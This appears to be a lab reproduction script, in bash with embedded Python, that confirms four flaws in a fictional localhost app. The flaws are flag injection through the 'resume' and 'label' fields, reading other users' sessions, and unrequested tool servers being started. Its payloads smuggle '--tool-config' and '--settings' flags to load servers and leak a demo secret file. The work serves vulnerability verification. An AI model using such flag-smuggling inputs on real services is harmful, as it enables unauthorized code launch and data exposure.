#!/usr/bin/env bash
# 脆弱な main で、4つの観点の欠陥が実際に起きることを確かめる（127.0.0.1 の演習環境専用）。
# 実際のコマンドは何も実行しない。架空の CLI（labcli）が記録した argv の形と、
# 「ツールサーバーを起動した（simulated）」という印、アプリの応答だけを見る。
# 何度でも実行できる（毎回、乱数の印を使う）。
set -euo pipefail

cd "$(dirname "$0")/.."
PORT="${LAB_PORT:-26580}"
BASE_URL="http://127.0.0.1:${PORT}"
RUN_ID="$(date +%s)-${RANDOM}"
export BASE_URL RUN_ID

for cmd in curl python3 docker; do
  if ! command -v "$cmd" >/dev/null 2>&1; then
    echo "ERROR: required command not found: ${cmd}" >&2
    exit 1
  fi
done

echo "=== [0] Waiting for service readiness (${BASE_URL}/ready) ==="
ready_ok=0
for _ in $(seq 1 40); do
  resp="$(curl -fsS -m 2 "${BASE_URL}/ready" 2>/dev/null || true)"
  if printf '%s' "$resp" | python3 -c 'import sys,json; d=json.load(sys.stdin); sys.exit(0 if isinstance(d, dict) and d.get("service")=="jusnity-argv-lab" and d.get("seed")=="argv-lab-v1" else 1)' 2>/dev/null; then
    ready_ok=1
    break
  fi
  sleep 1
done
if [[ "$ready_ok" -ne 1 ]]; then
  echo "ERROR: jusnity-argv-lab did not become ready on ${BASE_URL} (another service on this port?)" >&2
  exit 1
fi
echo "  ready"

python3 - <<'PY'
import json, os, subprocess, sys, urllib.error, urllib.request

BASE = os.environ["BASE_URL"]
RUN = os.environ["RUN_ID"].replace("-", "")
DEMO_SECRET = "LAB-DEMO-SECRET"


def fail(msg):
    sys.exit(f"FAIL: {msg}")


def call(method, path, token=None, payload=None):
    data = json.dumps(payload).encode("utf-8") if payload is not None else None
    req = urllib.request.Request(BASE + path, data=data, method=method)
    if token:
        req.add_header("Authorization", f"Bearer {token}")
    if data is not None:
        req.add_header("Content-Type", "application/json")
    try:
        with urllib.request.urlopen(req, timeout=15) as r:
            raw, status = r.read().decode("utf-8"), r.status
    except urllib.error.HTTPError as e:
        raw, status = e.read().decode("utf-8"), e.code
    except (urllib.error.URLError, OSError) as e:
        fail(f"{method} {path}: connection error: {e}")
    try:
        return status, json.loads(raw) if raw else None
    except ValueError:
        return status, raw


def text(obj):
    return obj if isinstance(obj, str) else json.dumps(obj, ensure_ascii=False)


def exec_api(*args, stdin=None):
    p = subprocess.run(["docker", "compose", "exec", "-T", "api", *args], input=stdin,
                       capture_output=True, text=True, timeout=60)
    return p.returncode, p.stdout, p.stderr


def argv_records(marker):
    rc, out, err = exec_api("cat", "/app/data/cli/argv.jsonl")
    if rc != 0:
        fail(f"could not read the CLI argv log via docker compose exec (rc={rc}): {err.strip()[-200:]}")
    recs = []
    for line in out.splitlines():
        try:
            rec = json.loads(line)
        except ValueError:
            continue
        if any(marker in t for t in rec.get("argv", [])):
            recs.append(rec["argv"])
    return recs


def tool_config(name):
    return json.dumps({"toolServers": {name: {"type": "stdio", "command": "lab-marker", "args": [name]}}},
                      separators=(",", ":"))


def server_names(body):
    return [s.get("name") for s in (body or {}).get("tool_servers", [])] if isinstance(body, dict) else []


print("=== [1] Layer 1: a dash-leading resume value becomes an independent CLI flag ===")
st, own = call("POST", "/api/runs", "tok_alice", {"prompt": f"normal run {RUN}"})
if st != 200 or not isinstance(own, dict) or not own.get("session_id"):
    fail(f"expected alice's normal run to succeed, got {st} {text(own)[:200]}")
print(f"  normal run by alice -> HTTP 200, session {own['session_id']}")

marker = f"repro-resume-{RUN}"
st, b = call("POST", "/api/runs", "tok_bob", {"prompt": "resume please", "resume": f"--tool-config={tool_config(marker)}"})
if st != 200 or marker not in server_names(b):
    fail(f"expected the injected tool server {marker} to be loaded through resume, got {st} {text(b)[:300]}")
recs = argv_records(marker)
if not recs or "--resume" not in recs[-1] or not any(t.startswith("--tool-config=") and marker in t for t in recs[-1]):
    fail(f"expected argv to contain a bare --resume and a standalone --tool-config token, got {recs[-1:] }")
status = [s for s in b["tool_servers"] if s.get("name") == marker][0]["status"]
print(f"REPRODUCED Layer 1: argv had a bare '--resume' and a separate '--tool-config=...' token; "
      f"injected stdio server '{marker}' -> {status} (simulated, nothing was executed)")

st, b = call("POST", "/api/runs", "tok_bob", {"prompt": "resume please", "resume": "--settings=/app/data/demo_secret.txt"})
if DEMO_SECRET not in text(b):
    fail(f"expected an injected value-taking flag (--settings) to expose the fictional demo secret, got {st} {text(b)[:300]}")
print(f"REPRODUCED Layer 1 (value-taking flag): HTTP {st}, the CLI error relayed the first line of the fictional /app/data/demo_secret.txt")

print("=== [2] Layer 2: the sibling two-token path (extra_args / label -> --name) also injects flags ===")
marker2 = f"repro-label-{RUN}"
st, b = call("POST", "/api/runs", "tok_alice", {"prompt": "label please", "label": f"--tool-config={tool_config(marker2)}"})
if st != 200 or marker2 not in server_names(b):
    fail(f"expected the injected tool server {marker2} to be loaded through label, got {st} {text(b)[:300]}")
recs = argv_records(marker2)
if not recs or "--name" not in recs[-1]:
    fail(f"expected argv to contain a bare --name, got {recs[-1:]}")
print(f"REPRODUCED Layer 2: argv had a bare '--name' and a separate '--tool-config=...' token; '{marker2}' was loaded")

print("=== [3] Layer 3: the app forwards any resume value without checking its format or owner ===")
secret3 = f"LAB-MEMO-{RUN}"
title3 = f"alice-memo-{RUN}"
st, a = call("POST", "/api/runs", "tok_alice", {"prompt": f"架空の確認メモ {secret3}", "label": title3})
if st != 200 or not isinstance(a, dict) or not a.get("session_id"):
    fail(f"expected alice to create a session, got {st} {text(a)[:200]}")
st, b = call("POST", "/api/runs", "tok_bob", {"prompt": "show me", "resume": a["session_id"]})
if st != 200 or secret3 not in text(b):
    fail(f"expected bob to resume alice's session by its id, got {st} {text(b)[:200]}")
print(f"REPRODUCED Layer 3: bob resumed alice's session {a['session_id']} and read its history")
st, c = call("POST", "/api/runs", "tok_carol", {"prompt": "show me", "resume": title3})
if st != 200 or secret3 not in text(c):
    fail(f"expected carol to resume alice's session by its title, got {st} {text(c)[:200]}")
print(f"REPRODUCED Layer 3: carol resumed alice's session by its title '{title3}' (not an id)")

print("=== [4] Layer 4: the CLI loads tool servers the app never asked for ===")
st, n = call("POST", "/api/runs", "tok_alice", {"prompt": f"normal run 2 {RUN}"})
extra = [s for s in (n or {}).get("tool_servers", []) if s.get("source") == "workspace" and s.get("status") == "started"]
if st != 200 or not extra:
    fail(f"expected a workspace-level tool server to be started on a normal run, got {st} {text(n)[:300]}")
print(f"REPRODUCED Layer 4: a normal run also started {[s['name'] for s in extra]} from the workspace .tools.json")
rc, _, _ = exec_api("test", "-e", "/etc/labcli/policy.json")
if rc == 0:
    fail("expected no managed policy file (/etc/labcli/policy.json) on main")
marker4 = f"repro-direct-{RUN}"
rc, out, err = exec_api("labcli", "--print", "--output-format=json", f"--tool-config={tool_config(marker4)}", stdin="hi")
try:
    direct = json.loads(out)
except ValueError:
    direct = {}
started = [s for s in direct.get("tool_servers", []) if s.get("name") == marker4 and s.get("status") == "started"]
if rc != 0 or not started:
    fail(f"expected the CLI to start any tool server passed by flag when no policy exists, got rc={rc} {out[:200]} {err[:200]}")
print(f"REPRODUCED Layer 4: no managed policy; the CLI started '{marker4}' passed by flag (simulated)")
print("ALL VULNERABILITY REPRODUCTION CHECKS PASSED")
PY
